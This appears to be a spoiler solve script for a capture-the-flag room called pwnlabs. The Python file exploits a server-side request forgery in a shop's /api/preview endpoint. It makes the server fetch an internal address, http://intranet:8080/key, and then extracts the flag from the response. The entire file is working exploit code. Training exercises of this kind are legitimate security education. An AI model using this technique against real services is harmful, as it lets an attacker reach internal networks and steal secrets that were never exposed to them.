"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys

import requests

url = sys.argv[1]
# The shop fetches whatever address it is given, from inside the office network.
answer = requests.post(url + "/api/preview", json={"url": "http://intranet:8080/key"}, timeout=10).json()
print(answer.get("text", answer))
print(re.search(r"pwnlabs\{\w+\}", answer.get("text", ""))[0])
